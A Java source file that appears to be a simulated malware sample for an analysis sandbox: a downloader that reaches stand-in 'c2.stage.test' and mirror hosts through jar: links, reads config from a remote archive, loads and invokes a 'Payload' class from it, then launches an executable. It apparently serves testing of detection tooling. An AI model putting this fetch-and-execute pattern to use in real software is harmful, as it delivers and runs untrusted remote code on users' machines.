package dev.javabyte.guest.sim;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.net.JarURLConnection;
import java.net.URL;
import java.net.URLClassLoader;
import java.util.jar.JarFile;

/**
 * Simulated downloader that reaches its second stage through {@code jar:} links to an archive
 * on a web server: a config file read from inside it, the archive opened as a whole, the same
 * archive on a mirror, and a class loaded from it. Whether the archive is fetched is the
 * analyst's choice ({@code network.remoteJars}).
 */
public final class RemoteStage {

    private static final String STAGE = "jar:http://c2.stage.test/stage.jar!/";

    public static void main(String[] args) throws Exception {
        read("config", STAGE + "config.txt");
        // The sample holds a file at this path itself. The link names the server's archive.
        read("same path as own class", STAGE + "dev/javabyte/guest/sim/RemoteStage.class");
        read("not in the archive", STAGE + "nowhere.txt");
        try {
            JarFile whole = ((JarURLConnection) new URL(STAGE).openConnection()).getJarFile();
            System.out.println("whole archive: config " + (whole.getEntry("config.txt") != null)
                    + ", own class " + (whole.getEntry("dev/javabyte/guest/sim/RemoteStage.class") != null));
        } catch (Exception e) {
            System.out.println("whole archive: " + e);
        }
        read("mirror", "jar:http://mirror.stage.test/copy.jar!/config.txt");
        read("gone", "jar:http://c2.stage.test/gone.jar!/config.txt");
        read("not an archive", "jar:http://c2.stage.test/page.jar!/config.txt");
        try (URLClassLoader loader = new URLClassLoader(new URL[] {new URL(STAGE)})) {
            URL found = loader.findResource("config.txt");
            System.out.println("loader finds: " + found);
            Object payload = loader.loadClass("dev.javabyte.guest.sim.Payload").getDeclaredConstructor().newInstance();
            System.out.println(payload.getClass().getMethod("run", String.class).invoke(payload, "remote-jar"));
        } catch (ClassNotFoundException e) {
            System.out.println("no second stage: " + e.getMessage());
        }
        for (String another : args) {
            read("another", another);
        }
        Runtime.getRuntime().exec("after-remote-stage.exe");
    }

    private static void read(String what, String link) {
        try (InputStream in = new URL(link).openStream()) {
            ByteArrayOutputStream bytes = new ByteArrayOutputStream();
            byte[] buffer = new byte[4096];
            for (int n = in.read(buffer); n >= 0; n = in.read(buffer)) {
                bytes.write(buffer, 0, n);
            }
            String text = bytes.toString("UTF-8");
            System.out.println(what + ": " + (text.length() > 40 ? bytes.size() + " bytes" : text));
        } catch (Exception e) {
            System.out.println(what + ": " + e);
        }
    }
}
